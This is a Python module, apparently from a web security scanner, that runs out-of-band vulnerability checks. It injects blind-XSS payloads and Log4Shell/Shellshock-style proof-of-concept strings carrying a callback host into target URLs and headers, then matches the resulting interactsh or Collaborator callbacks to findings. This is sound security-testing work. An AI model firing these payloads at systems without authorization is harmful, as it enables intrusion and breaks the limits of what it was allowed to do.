from __future__ import annotations
import asyncio
import re
import inspect
import json as _json
import logging
import threading
import time
import uuid
from collections import defaultdict
from dataclasses import dataclass
from importlib import import_module
from importlib.util import find_spec
from typing import Any, Dict, Iterable, List, Optional, Protocol, Sequence
from urllib.parse import urlencode, parse_qsl, urlsplit, urlunsplit
import requests as _req
from websecure.core.concurrency import ContextThreadPoolExecutor

_logger = logging.getLogger(__name__)

# --- Dynamic Imports for Resilience ---
httpx = import_module('httpx') if find_spec('httpx') is not None else None

def _replace_query_param(url, key, value):
    p = urlsplit(url)
    q = parse_qsl(p.query, keep_blank_values=True)
    rep = False; out = []
    for k, v in q:
        if not rep and k == key:
            out.append((k, value)); rep = True
        else:
            out.append((k, v))
    if not rep: out.append((key, value))
    return urlunsplit((p.scheme, p.netloc, p.path, urlencode(out), p.fragment))

# =========================== OOB Token Registry ===========================
# Tarayıcı bir OOB yükü gönderirken jetonu NE için gönderdiğini (tür, uç, parametre,
# yük) buraya yazar; finalize OAST fazı gelen etkileşimi jetonla eşleyip bulguyu
# ADIYLA raporlar ("Log4Shell — Critical"). Kayıt yokken her geri çağrı yalnız genel
# "OAST/OOB Interaction" olarak düşüyordu: hangi açık, hangi parametre bilinmiyordu.
_OOB_REGISTRY: Dict[str, Dict[str, Any]] = {}
_OOB_REGISTRY_LOCK = threading.Lock()
_OOB_REGISTRY_MAX = 5000


def new_oob_token(prefix: str = "ws") -> str:
    """DNS etiketine uygun kısa jeton (küçük harf + rakam, ≤ 20)."""
    return (prefix + uuid.uuid4().hex[:12]).lower()


def register_oob_token(token: str, meta: Dict[str, Any]) -> None:
    """``token`` → bulgu bilgisi (type, url, param, payload, severity_dns,
    severity_strong). Üst sınırı aşan kayıt atlanır (bellek)."""
    if not token:
        return
    with _OOB_REGISTRY_LOCK:
        if len(_OOB_REGISTRY) < _OOB_REGISTRY_MAX:
            _OOB_REGISTRY[str(token).lower()] = dict(meta or {})


def registered_oob_tokens() -> Dict[str, Dict[str, Any]]:
    with _OOB_REGISTRY_LOCK:
        return dict(_OOB_REGISTRY)


def clear_oob_registry() -> None:
    with _OOB_REGISTRY_LOCK:
        _OOB_REGISTRY.clear()


# =========================== Token & Payload Generation ===========================

def gen_token(prefix: str = "t") -> str:
    return f"{prefix}-{uuid.uuid4().hex[:12]}-{int(time.time())}"


def token_url(http_base: str, token: str) -> str:
    hb = (http_base or "").rstrip("/")
    return f"{hb}/t/{token}" if hb else f"/t/{token}"

def token_dns(dns_domain: str, token: str) -> str:
    domain = (dns_domain or "").strip(".")
    return f"{token}.{domain}" if domain else token

def build_payloads(
    root_domain: str,
    token: str,
    schemes: Sequence[str] = ("http", "https"),
    include_dns: bool = True,
    include_http: bool = True,
    include_bxss: bool = True,
) -> Dict[str, List[str]]:
    root = (root_domain or "").strip(".")
    host = f"{token}.{root}" if root else token
    payloads: Dict[str, List[str]] = defaultdict(list)

    if include_dns:
        payloads["dns"].append(host)
    if include_http:
        for sc in schemes:
            payloads["http"].append(f"{sc}://{host}/hit?t={token}")
    if include_bxss:
        payloads["bxss"].append(f"<img src=//{host}/bxss?i={token}>")
        payloads["bxss"].append(f"<script src=//{host}/bxss.js?i={token}></script>")
        payloads["bxss"].append(f"javascript:fetch('//{host}/j?i={token}')")
    
    payloads["artifacts"] = [
        token_dns(root_domain, token),
        token_url(f"https://{root}" if root else "", token),
    ]
    return dict(payloads)

# ======================= Query Helpers =======================

def replace_query_param(url: str, key: str, value: Optional[str]) -> str:
    if value is None:
        pr = urlsplit(url)
        q = [(k, v) for (k, v) in parse_qsl(pr.query, keep_blank_values=True) if k != key]
        return urlunsplit((pr.scheme, pr.netloc, pr.path, urlencode(q, doseq=True), pr.fragment))
    
    return _replace_query_param(url, key, value)

def inject_query(url: str, key: str, value: Optional[str]) -> str:
    return replace_query_param(url, key, value)

# =========================== Config & Interface ===========================

@dataclass
class OSATConfig:
    enabled: bool = True
    provider: str = "generic"
    root_domain: str = ""
    api_url: str = ""
    api_key: str = ""
    poll_interval: float = 10.0
    timeout: int = 120
    enable_dns: bool = True
    enable_http: bool = True
    enable_bxss: bool = True
    payload_prefix: str = "x"
    dns_domain: str = ""
    token_prefix: str = ""
    verify_tls: bool = True
    proxy: Optional[str] = None
    # interactsh-client ikilisinin `-json -o` etkileşim dosyası (startup yazar).
    interactsh_output: str = ""

    @classmethod
    def from_dict(cls, d: Optional[Dict[str, Any]]) -> "OSATConfig":
        d = d or {}
        cfg = cls(
            enabled=bool(d.get("enabled", True)),
            provider=str(d.get("provider", "generic")),
            root_domain=str(d.get("root_domain", d.get("dns_domain", ""))),
            api_url=str(d.get("api_url", "")),
            api_key=str(d.get("api_key", "")),
            poll_interval=float(d.get("poll_interval", 10.0)),
            timeout=int(d.get("timeout", 120)),
            enable_dns=bool(d.get("enable_dns", True)),
            enable_http=bool(d.get("enable_http", True)),
            enable_bxss=bool(d.get("enable_bxss", True)),
            payload_prefix=str(d.get("payload_prefix", d.get("token_prefix", "x"))),
            dns_domain=str(d.get("dns_domain", d.get("root_domain", ""))),
            token_prefix=str(d.get("token_prefix", d.get("payload_prefix", ""))),
            verify_tls=bool(d.get("verify_tls", True)),
            proxy=d.get("proxy", None),
            interactsh_output=str(d.get("interactsh_output")
                                  or (d.get("interactsh") or {}).get("output_file") or ""),
        )
        if not cfg.dns_domain and cfg.root_domain: cfg.dns_domain = cfg.root_domain
        if not cfg.token_prefix and cfg.payload_prefix: cfg.token_prefix = cfg.payload_prefix
        if not cfg.payload_prefix and cfg.token_prefix: cfg.payload_prefix = cfg.token_prefix
        return cfg

class IOSATClient(Protocol):
    async def new_token(self) -> str: ...
    def payloads_for(self, token: str) -> Dict[str, List[str]]: ...
    async def poll_async(self, interested_tokens: Iterable[str]) -> List[Dict[str, Any]]: ...
    async def aclose(self) -> None: ...

# =========================== Clients ===========================

class _BaseOSAT:
    def __init__(self, cfg: OSATConfig):
        if httpx is None:
            raise RuntimeError("httpx required: pip install httpx[http2]")
        self.cfg = cfg
        ac_params = set(inspect.signature(httpx.AsyncClient).parameters.keys())
        client_kwargs: Dict[str, Any] = {}
        if "verify" in ac_params: client_kwargs["verify"] = cfg.verify_tls
        if "timeout" in ac_params: client_kwargs["timeout"] = httpx.Timeout(cfg.timeout)
        if find_spec("h2") is not None and "http2" in ac_params: client_kwargs["http2"] = True
        if cfg.proxy:
            if "proxy" in ac_params: client_kwargs["proxy"] = cfg.proxy
            elif "proxies" in ac_params: client_kwargs["proxies"] = cfg.proxy
        # httpx.AsyncClient bağlantı havuzu, ilk kullanıldığı event loop'a bağlanır.
        # OAST sync sarmalayıcıları (poll_events_sync vb.) her çağrıda yeni bir loop
        # açıp kapattığı için TEK bir client'ı kapanmış loop'ta yeniden kullanmak
        # "[OAST] interactsh kayıt hatası: Event loop is closed" hatası veriyordu.
        # Çözüm: client'ı çalışan loop'a göre tembel/loop-bilinçli (yeniden) oluştur.
        self._client_kwargs: Dict[str, Any] = client_kwargs
        self._client_obj = None
        self._client_loop = None

    def _make_async_client(self):
        return httpx.AsyncClient(**dict(self._client_kwargs))

    @property
    def _client(self):
        try:
            cur = asyncio.get_running_loop()
        except RuntimeError:
            cur = None
        loop = self._client_loop
        if (self._client_obj is None
                or loop is not cur
                or (loop is not None and loop.is_closed())):
            self._client_obj = self._make_async_client()
            self._client_loop = cur
        return self._client_obj

    @_client.setter
    def _client(self, value):
        # Geriye dönük uyumluluk: doğrudan atama (örn. testler) hâlâ çalışsın.
        self._client_obj = value
        try:
            self._client_loop = asyncio.get_running_loop()
        except RuntimeError:
            self._client_loop = None

    async def aclose(self) -> None:
        obj = self._client_obj
        if obj is not None:
            try:
                await obj.aclose()
            except Exception as _swallowed:
                _logger.debug("%s yutuldu: %r", "core.oast.aclose", _swallowed)

class GenericOSATClient(_BaseOSAT, IOSATClient):
    async def new_token(self) -> str:
        return gen_token(self.cfg.payload_prefix or "x")
    
    def payloads_for(self, token: str) -> Dict[str, List[str]]:
        return build_payloads(self.cfg.root_domain, token, include_dns=self.cfg.enable_dns, include_http=self.cfg.enable_http, include_bxss=self.cfg.enable_bxss)

    async def poll_async(self, interested_tokens: Iterable[str]) -> List[Dict[str, Any]]:
        found = []
        if not self.cfg.api_url: return found
        tokens = sorted({t for t in (interested_tokens or []) if t})
        if not tokens: return found
        
        headers = {}
        if self.cfg.api_key: headers["Authorization"] = f"Bearer {self.cfg.api_key}"
        
        try:
            r = await self._client.get(self.cfg.api_url, params={"tokens": ",".join(tokens)}, headers=(headers or None))
            if r.status_code == 200:
                data = r.json() or {}
                for ev in (data.get("events") or []):
                    if str(ev.get("token", "")) in tokens: found.append(ev)
        except Exception as exc:
            _logger.debug("[OAST] poll_async error: %s", exc)
        return found

def read_interactsh_events(path: str) -> List[Dict[str, Any]]:
    """interactsh-client'ın ``-json -o`` etkileşim dosyasını (JSONL) oku.

    İkili dosyaya satır satır yazar; okuma anında yarım kalan son satır ya da bozuk
    satır atlanır (bir sonraki poll'da tam okunur). Dosya henüz yoksa (hiç etkileşim
    gelmediyse ikili oluşturmamış olabilir) boş liste."""
    if not path:
        return []
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            lines = fh.readlines()
    except OSError:
        return []
    events: List[Dict[str, Any]] = []
    for line in lines:
        line = line.strip()
        if not line:
            continue
        try:
            ev = _json.loads(line)
        except ValueError:
            continue
        if isinstance(ev, dict):
            events.append(ev)
    return events


def match_oast_token(event: Dict[str, Any], tokens: Iterable[str]) -> Optional[str]:
    """Etkileşimi enjekte ettiğimiz token'a bağla.

    Yük alanı ``<token>.<correlation-id+nonce>.<sunucu>`` olduğundan token, olayın
    ``full-id`` etiketlerinden biridir (DNS ve HTTP Host). Yoksa ham istekte ayraçlı
    arama yapılır (kısa token'ın başka kelimenin içinde eşleşmesi engellenir)."""
    toks = [str(t) for t in (tokens or []) if t]
    if not toks or not isinstance(event, dict):
        return None
    labels = set(str(event.get("full-id") or "").lower().split("."))
    for t in toks:
        if t.lower() in labels:
            return t
    raw = str(event.get("raw-request") or "")
    for t in toks:
        if re.search(r"(?<![A-Za-z0-9-])" + re.escape(t) + r"(?![A-Za-z0-9-])", raw):
            return t
    return None


class InteractshClient(IOSATClient):
    """interactsh OAST istemcisi — ``interactsh-client`` ikilisinin oturumuna bağlı.

    interactsh protokolünü (istemci-üretimi correlation-id + RSA kayıt, AES şifreli
    poll) ikili konuşur: ``startup.ensure_interactsh`` onu ``-json -o <dosya>`` ile
    başlatır ve kayıtlı alanı (``<cid+nonce>.oast.live``) ``cfg['oast']``'a yazar.
    Bu sınıf yükleri o alanın ALTINA kurar (``<token>.<alan>`` — sunucu correlation-id'yi
    etiketlerden çözer, alt etiketli etkileşim de bu oturuma düşer) ve etkileşimleri
    ikilinin JSONL çıktısından okuyup token ile eşler.

    Eski Python HTTP kaydı protokolü yanlış konuşuyordu (correlation-id göndermiyor,
    sunucunun alan döndürmesini bekliyordu, AES-GCM varsayıyordu); Tor socket yaması
    altında httpx'in fırlattığı ExceptionGroup da requests yedeğini atlatıyordu →
    kör/OOB tespit hiç çalışmadı (circlecoffee 2026-12-13)."""

    def __init__(self, cfg: OSATConfig):
        self.cfg = cfg
        self._registered = False
        self._register_failed = False

    def _root(self) -> str:
        return (self.cfg.root_domain or self.cfg.dns_domain or "").strip(".")

    async def _ensure_registered(self) -> None:
        if self._registered or self._register_failed:
            return
        if self.cfg.interactsh_output and self._root():
            self._registered = True
            _logger.info("[OAST] interactsh-client oturumu bağlı: domain=%s", self._root())
            return
        self._register_failed = True
        _logger.warning(
            "[OAST] interactsh-client oturumu yok (ikili indirilemedi ya da sunucuya "
            "kayıt olamadı) → kör/OOB callback doğrulaması bu tarama için ATLANDI. "
            "Diğer tespitler (time-based, differential, error-based) normal çalışır.")

    async def new_token(self) -> str:
        await self._ensure_registered()
        return gen_token(self.cfg.payload_prefix or "x")

    def payloads_for(self, token: str) -> Dict[str, List[str]]:
        return build_payloads(
            self._root(), token,
            include_dns=self.cfg.enable_dns,
            include_http=self.cfg.enable_http,
            include_bxss=self.cfg.enable_bxss,
        )

    async def poll_async(self, interested_tokens: Iterable[str]) -> List[Dict[str, Any]]:
        await self._ensure_registered()
        if not self._registered:
            return []
        tokens = set(interested_tokens or [])
        found: List[Dict[str, Any]] = []
        for ev in read_interactsh_events(self.cfg.interactsh_output):
            tok = match_oast_token(ev, tokens)
            if tok:
                found.append({
                    "token": tok,
                    "raw": ev,
                    "ts": ev.get("timestamp") or ev.get("time"),
                    "protocol": ev.get("protocol", ""),
                    "remote_address": ev.get("remote-address", ""),
                })
        return found

    async def aclose(self) -> None:
        return None


def create_osat_client(cfg: OSATConfig) -> IOSATClient:
    p = (cfg.provider or "generic").strip().lower()
    if p == "interactsh": return InteractshClient(cfg)
    if p in ("collaborator", "burp", "enhanced_collaborator", "burp_pro", "oast_pro"):
        # EnhancedCollaboratorClient is defined later in this module; resolve lazily
        _cls = globals().get("EnhancedCollaboratorClient")
        if _cls is not None:
            return _cls(cfg)
    return GenericOSATClient(cfg)

# =========================== Sync Wrapper ===========================

class OASTClient:
    def __init__(self, session=None, cfg_dict: dict | None = None):
        self.cfg = OSATConfig.from_dict(cfg_dict or {})
        self._client: IOSATClient = create_osat_client(self.cfg)

    def register(self): return {"ok": True}

    def is_oob_live(self, timeout: float = 30.0) -> bool:
        """OOB kanalının GERÇEKTEN kullanılabilir olup olmadığını döndür.

        İç istemcinin kaydını (interactsh register) bir kez senkron tetikler.
        Kayıt başarısızsa (örn. `TypeError: argument 1 must be str, not bytes`,
        ağ hatası, SOCKS) ``False`` döner. Çağıran (main OAST fazı) bunu görüp
        TÜM fazı atlayabilir — aksi halde kayıt-ölü bir kanala her hedef için
        OOB payload atıp timeout'a düşmek 90+ DAKİKA boşa harcıyordu (0 bulgu).

        Kayıt kavramı olmayan basit/stub istemcilerde (``_ensure_registered``
        yoksa) güvenli tarafta kalıp ``True`` döner.
        """
        client = self._client
        ensure = getattr(client, "_ensure_registered", None)
        if ensure is None or not callable(ensure):
            return True  # registrasyon kavramı yok → engelleme

        def _run() -> None:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                loop.run_until_complete(asyncio.wait_for(ensure(), timeout))
            except Exception as exc:
                _logger.debug("[OAST] is_oob_live registrasyon denemesi hata: %r", exc)
            finally:
                _close_loop(loop, client)

        try:
            with ContextThreadPoolExecutor(max_workers=1) as ex:
                ex.submit(_run).result(timeout=timeout + 10)
        except Exception as exc:
            _logger.debug("[OAST] is_oob_live yürütme hatası: %r", exc)
            return False

        if getattr(client, "_register_failed", False):
            return False
        return bool(getattr(client, "_registered", False))

    def get_host(self) -> str:
        """Yük enjeksiyonu için OOB alan kökü; canlı alan yoksa boş dizgi.

        Eskiden "oast.example.com" yer tutucusu dönüyordu → kanal yokken yükler
        geri çağrısı asla alınamayacak bir adrese gidiyordu (boşa istek). Çağıran
        boş dönüşte OOB adımını atlamalıdır. interactsh'te alan yalnız ikili
        oturumundan gelir; config'deki statik root_domain (ör. oast.me) kayıtsızdır."""
        if isinstance(self._client, InteractshClient) and not self.cfg.interactsh_output:
            return ""
        return (self.cfg.root_domain or self.cfg.dns_domain or "").strip(".")


    def poll(self, handle) -> dict:
        tokens = handle.get("tokens", []) if isinstance(handle, dict) else list(handle or [])
        return {"events": poll_events_sync(self._client, tokens)}

    @property
    def iosat(self) -> IOSATClient: return self._client

def _close_loop(loop, client=None) -> None:
    """Olay döngüsünü kapatmadan önce istemcinin bu döngüye bağlı httpx bağlantısını
    kapatır (aclose) — her senkron sarmalayıcı yeni döngü açtığından, aksi halde her
    çağrıda bir AsyncClient açık kalıp sızıyordu."""
    try:
        aclose = getattr(client, "aclose", None)
        if callable(aclose):
            loop.run_until_complete(aclose())
    except Exception as exc:
        _logger.debug("[OAST] istemci kapatma hatası: %r", exc)
    try:
        loop.run_until_complete(loop.shutdown_asyncgens())
    except Exception as _swallowed:
        _logger.debug("%s yutuldu: %r", "core.oast._close_loop", _swallowed)
    loop.close()


def poll_events_sync(client: IOSATClient, tokens: Sequence[str], timeout: Optional[int] = None) -> List[Dict[str, Any]]:
    def _run():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        coro = client.poll_async(tokens)
        if timeout is not None:
            coro = asyncio.wait_for(coro, timeout)
        try:
            return loop.run_until_complete(coro)
        except Exception as _swallowed:
            _logger.debug("%s yutuldu: %r", "core.oast._run", _swallowed)
            return []
        finally:
            _close_loop(loop, client)
            
    with ContextThreadPoolExecutor(max_workers=1) as ex:
        return ex.submit(_run).result()

def run_oast_on_target(
    session,
    *,
    target: dict,
    oast_client: OASTClient,
    discovered: dict | None = None,
    report_cb=None,
    limits: dict | None = None,
    auth_ctx=None
):
    url = (target or {}).get("url") or ""
    cfg = getattr(oast_client, "cfg", OSATConfig())
    client = getattr(oast_client, "iosat", None) or create_osat_client(cfg)
    max_per_loc = int((limits or {}).get("max_injections_per_loc", 3))

    params = []
    if isinstance(discovered, dict):
        params.extend([str(x) for x in (discovered.get("query") or [])])
    if not params:
        params = ["q", "id", "redirect", "return", "next"]
    params = list(dict.fromkeys(params))[:10]

    headers = {} # _headers_from_auth_ctx(auth_ctx)
    cookies = {} # _cookies_from_auth_ctx(auth_ctx)

    tokens = []
    attempted = []
    
    # Use passed-in session for target-facing requests (SmartSession circuit-breaker/rate-limit)
    _effective_session = session if session is not None else _req.Session()

    async def _async_inject():
        for k in params:
            tok = await client.new_token()
            tokens.append(tok)
            plds = client.payloads_for(tok)
            vals = (plds.get("http", []) + plds.get("dns", []))[:max_per_loc]

            for val in vals:
                inj_url = inject_query(url, k, val)
                try:
                    _effective_session.get(
                        inj_url,
                        headers=(headers or None),
                        cookies=(cookies or None),
                        timeout=6,
                        verify=True,
                    )
                    attempted.append({"url": url, "param": k, "injected": val, "oast_token": tok})
                except Exception as exc:
                    _logger.debug("[oast] Suppressed exception: %r", exc)

        # --- CVE PoC OOB payloads (Log4Shell / Shellshock / ...) ----------------
        # Wire the previously-orphaned CVEPayloadMap into the OOB correlation: give
        # each OOB-capable CVE its OWN token, substitute the token's callback host
        # into the PoC, and fire it via the CVE's natural injection points (headers
        # like User-Agent/X-Forwarded-For for Log4Shell/Shellshock + a query param).
        # Only payloads that actually carry our callback after substitution are kept
        # (path-traversal / reverse-shell PoCs that can't produce an OOB hit are
        # skipped), so a callback on a CVE token is a near-zero-FP, OOB-CONFIRMED
        # critical finding. The existing poll+correlate block below handles the hit.
        try:
            from websecure.core.payload_engine import CVEPayloadMap as _CVEMap
            _cmap = _CVEMap()
            _root = (getattr(cfg, "root_domain", "") or "").strip(".")
            for _cve_id in _cmap.list_cves():
                _info = _cmap.get_info(_cve_id) or {}
                _cve_tok = await client.new_token()
                _cb_host = (f"{_cve_tok}.{_root}" if _root else _cve_tok)
                _plds = [p for p in _cmap.get_payloads(_cve_id, callback_url=_cb_host)
                         if _cb_host in p]   # keep only OOB-detectable (callback present)
                if not _plds:
                    continue
                tokens.append(_cve_tok)
                _name = _info.get("name", _cve_id)
                _sev = _info.get("severity", "Critical")
                _hdrs = _info.get("headers") or []
                _label = f"{_cve_id} {_name} (OOB confirmed)"
                for _pl in _plds[:3]:
                    for _h in _hdrs[:4]:
                        try:
                            _effective_session.get(url, headers={_h: _pl}, timeout=6, verify=True)
                            attempted.append({"url": url, "param": f"header:{_h}", "injected": _pl,
                                              "oast_token": _cve_tok, "label": _label,
                                              "severity": _sev, "cve": _cve_id})
                        except Exception as _e:
                            _logger.debug("[oast] CVE header inject: %r", _e)
                    try:
                        _k = params[0] if params else "q"
                        _effective_session.get(inject_query(url, _k, _pl), timeout=6, verify=True)
                        attempted.append({"url": url, "param": _k, "injected": _pl,
                                          "oast_token": _cve_tok, "label": _label,
                                          "severity": _sev, "cve": _cve_id})
                    except Exception as _e:
                        _logger.debug("[oast] CVE param inject: %r", _e)
        except Exception as _e:
            _logger.debug("[oast] CVE OOB injection skipped: %r", _e)
    
    # Run async injection sync
    with ContextThreadPoolExecutor(max_workers=1) as ex:
        def _runner():
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                loop.run_until_complete(_async_inject())
            finally:
                _close_loop(loop, client)
        ex.submit(_runner).result()

    # Wait for DNS propagation before polling (interactsh callbacks typically arrive in 3-15s)
    _dns_wait = getattr(cfg, "dns_propagation_wait", 10)
    time.sleep(_dns_wait)

    # Poll
    found = poll_events_sync(client, tokens, timeout=getattr(cfg, "poll_interval", 20) + 10)
    
    # Correlate
    results = []
    found_tokens = {str(ev.get("token")): ev for ev in found}
    _seen_cve_tokens: set = set()   # report each CVE (one token) once, not per inject point
    for att in attempted:
        tok = att["oast_token"]
        ev = found_tokens.get(tok)
        if ev:
            # A CVE token bundles several inject points (headers + param) under one
            # token; a single callback confirms the CVE — emit it once.
            _cve = att.get("cve")
            if _cve:
                if tok in _seen_cve_tokens:
                    continue
                _seen_cve_tokens.add(tok)
            # Determine confidence based on how the token was matched
            ev_token = str(
                ev.get("token") or ev.get("unique-id") or ev.get("unique_id") or ""
            )
            if ev_token and ev_token == tok:
                confidence: float = 1.0
            else:
                raw = str(ev.get("raw-request") or ev.get("request") or "")
                confidence = 0.7 if (raw and tok in raw.split()) else 0.3
            confidence_label = (
                "Confirmed" if confidence >= 0.9
                else "Probable" if confidence >= 0.6
                else "Possible"
            )
            _res = {
                "type": att.get("label") or "OAST",
                "severity": att.get("severity") or "High",
                "url": att["url"],
                "param": att["param"],
                "injected": att["injected"],
                "details": ev,
                "confidence": confidence,
                "confidence_label": confidence_label,
            }
            if _cve:
                _res["cve"] = _cve
            results.append(_res)

    if report_cb:
        for r in results: report_cb(r)

    return results

# Helper exports for injection

# ============================================================================
# PERSISTENT OAST POLLING THREAD
# ============================================================================

class OASTPollerThread:
    """
    Background thread that polls OAST server during active scans.
    When a callback arrives, it marks the corresponding finding as verified.
    """

    def __init__(self, client, poll_interval: float = 5.0):
        self._client = client
        self._poll_interval = poll_interval
        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._token_map: Dict[str, dict] = {}  # token -> finding dict ref
        self._lock = threading.Lock()
        self._callbacks_received: List[dict] = []


    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop_event.clear()
        self._thread = threading.Thread(target=self._poll_loop, daemon=True, name="OASTPoller")
        self._thread.start()
        _logger.info("[OAST] Polling thread started")

    def stop(self, timeout: float = 10.0) -> None:
        self._stop_event.set()
        if self._thread:
            self._thread.join(timeout=timeout)
        _logger.info(f"[OAST] Polling thread stopped. Total callbacks: {len(self._callbacks_received)}")


    def _poll_loop(self) -> None:
        while not self._stop_event.is_set():
            try:
                self._do_poll()
            except Exception as e:
                _logger.debug(f"[OAST] Poll error: {e}")
            self._stop_event.wait(self._poll_interval)

    def _do_poll(self) -> None:
        try:
            tokens = list(self._token_map.keys())
            if not tokens:
                return
            events = poll_events_sync(self._client, tokens, timeout=int(self._poll_interval + 10))
            if events:
                self._process_events(events)
        except Exception as e:
            _logger.debug(f"[OAST] Client poll failed: {e}")

    @staticmethod
    def _confidence_label(score: float) -> str:
        """Human-readable label for a numeric confidence score."""
        if score >= 0.9:
            return "Confirmed"
        if score >= 0.6:
            return "Probable"
        return "Possible"

    def _process_events(self, events) -> None:
        with self._lock:
            for event in (events if isinstance(events, list) else [events]):
                self._callbacks_received.append(event)
                for token, finding in self._token_map.items():
                    matched = False
                    confidence: float = 0.3  # default: timed injection, no confirmed event
                    if isinstance(event, dict):
                        # Exact match on known token fields first (no false positives)
                        ev_token = str(
                            event.get("token")
                            or event.get("unique-id")
                            or event.get("unique_id")
                            or ""
                        )
                        if ev_token and ev_token == token:
                            matched = True
                            confidence = 1.0  # exact field match — fully confirmed
                        if not matched:
                            # Fallback: look inside raw request body using word-boundary check
                            raw = str(event.get("raw-request") or event.get("request") or "")
                            if raw and token in raw.split():
                                matched = True
                                confidence = 0.7  # word-boundary match in raw body — probable
                    else:
                        # Non-dict event: require token as a standalone word to reduce collision risk
                        ev_str = str(event)
                        if token in ev_str.split():
                            matched = True
                            confidence = 0.7  # word-boundary match in stringified event

                    if matched:
                        finding["verified"] = True
                        finding["oast_callback"] = str(event)[:200]
                        finding["confidence"] = confidence
                        finding["confidence_label"] = self._confidence_label(confidence)
                        finding["verification_method"] = "oast_dns_http_callback"
                        _logger.info(
                            f"[OAST] Verified finding via callback: token={token[:12]} "
                            f"confidence={confidence} ({self._confidence_label(confidence)})"
                        )
                        break  # one event verifies exactly one token — stop searching


# Global singleton - started/stopped by flow_runner
# Lock ensures thread-safe start/stop when multiple threads reach this simultaneously.
_GLOBAL_OAST_POLLER: Optional[OASTPollerThread] = None
_OAST_POLLER_LOCK = threading.Lock()


def start_global_oast_poller(cfg: dict = None) -> Optional[OASTPollerThread]:
    """Start the global OAST polling thread. Call at scan start."""
    global _GLOBAL_OAST_POLLER
    cfg = cfg or {}
    oast_cfg = cfg.get("oast", {})
    poll_interval = float(oast_cfg.get("poll_interval", 5.0))
    with _OAST_POLLER_LOCK:
        if _GLOBAL_OAST_POLLER is not None:
            return _GLOBAL_OAST_POLLER
        try:
            osat_cfg = OSATConfig.from_dict({
                "provider": oast_cfg.get("provider", "interactsh"),
                "root_domain": oast_cfg.get("root_domain", ""),
                "dns_domain": oast_cfg.get("dns_domain", ""),
                "api_key": oast_cfg.get("api_key", ""),
                "enable_dns": oast_cfg.get("enable_dns", True),
                "enable_http": oast_cfg.get("enable_http", True),
                "enable_bxss": oast_cfg.get("enable_bxss", False),
                "payload_prefix": oast_cfg.get("payload_prefix", "ws"),
                "interactsh": oast_cfg.get("interactsh") or {},
            })
            client = InteractshClient(osat_cfg)
            _GLOBAL_OAST_POLLER = OASTPollerThread(client, poll_interval=poll_interval)
            _GLOBAL_OAST_POLLER.start()
            _logger.info("[OAST] Global poller başlatıldı.")
            return _GLOBAL_OAST_POLLER
        except Exception as e:
            _logger.warning(f"[OAST] Could not start poller: {e}")
            return None


def stop_global_oast_poller() -> None:
    """Stop the global OAST polling thread. Call at scan end."""
    global _GLOBAL_OAST_POLLER
    with _OAST_POLLER_LOCK:
        if _GLOBAL_OAST_POLLER:
            _GLOBAL_OAST_POLLER.stop()
            _GLOBAL_OAST_POLLER = None


def get_oast_poller() -> Optional[OASTPollerThread]:
    """Get the current global OAST poller."""
    return _GLOBAL_OAST_POLLER

# ===========================================================================
# ADIM 10 — OAST / Out-of-Band: Multi-Protocol Channels & Advanced Features
# ===========================================================================


# ---------------------------------------------------------------------------
# 1. Multi-Protocol OOB Channel Payload Generators
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# 2. OOB Correlation Engine
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# 3. OAST Timing Analyzer
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# 4. DNS Rebinding Attacker
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# 5. OOB Data Exfiltrator (DNS TXT base32/hex)
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# 7. Enhanced CollaboratorClient (Burp Collaborator compat)
# ---------------------------------------------------------------------------

class EnhancedCollaboratorClient(_BaseOSAT, IOSATClient):
    """
    Burp Collaborator-compatible OAST client.
    Polls {api_url}/burpresults?biid={biid} for DNS/HTTP/SMTP interactions.
    Also supports OAST.pro and other Collaborator-compatible servers.
    """

    def __init__(self, cfg: OSATConfig):
        super().__init__(cfg)
        self._biid: Optional[str] = None
        self._registered = False

    async def _ensure_registered(self) -> None:
        # _register_failed: kayıt bir kez başarısız olduysa tekrar deneme (her
        # token/poll çağrısında yeniden denenip ~1000 tekrarlı WARNING basmasını önler).
        if self._registered or getattr(self, "_register_failed", False):
            return
        base = (self.cfg.api_url or "").rstrip("/")
        if not base:
            return
        try:
            r = await self._client.get(f"{base}/burpresults", timeout=httpx.Timeout(10))
            if r.status_code == 200:
                data = r.json() or {}
                self._biid = str(data.get("biid") or data.get("id") or uuid.uuid4().hex[:16])
                self._registered = True
        except Exception as e:
            _logger.debug(f"[Collaborator] Registration failed: {e}")
            self._biid = uuid.uuid4().hex[:16]
            self._registered = True

    async def new_token(self) -> str:
        await self._ensure_registered()
        sub = uuid.uuid4().hex[:8]
        if self._biid:
            return f"{sub}.{self._biid}"
        return gen_token("collab")

    def payloads_for(self, token: str) -> Dict[str, List[str]]:
        base = (self.cfg.api_url or "").rstrip("/")
        domain = base.replace("https://", "").replace("http://", "") or self.cfg.root_domain
        return build_payloads(domain, token)

    async def poll_async(self, interested_tokens: Iterable[str]) -> List[Dict[str, Any]]:
        await self._ensure_registered()
        base = (self.cfg.api_url or "").rstrip("/")
        if not base or not self._biid:
            return []
        tokens = set(interested_tokens or [])
        found: List[Dict[str, Any]] = []
        try:
            r = await self._client.get(
                f"{base}/burpresults",
                params={"biid": self._biid},
                timeout=httpx.Timeout(15),
            )
            if r.status_code == 200:
                data = r.json() or {}
                for ev in data.get("responses") or []:
                    client_data = str(ev.get("clientAddress") or "")
                    type_ = str(ev.get("type") or "dns").lower()
                    tok_match = next((t for t in tokens if t in str(ev)), "")
                    if tok_match:
                        found.append({
                            "token": tok_match,
                            "protocol": type_,
                            "remote_address": client_data,
                            "ts": ev.get("time"),
                            "raw": ev,
                        })
        except Exception as e:
            _logger.debug(f"[Collaborator] Poll error: {e}")
        return found
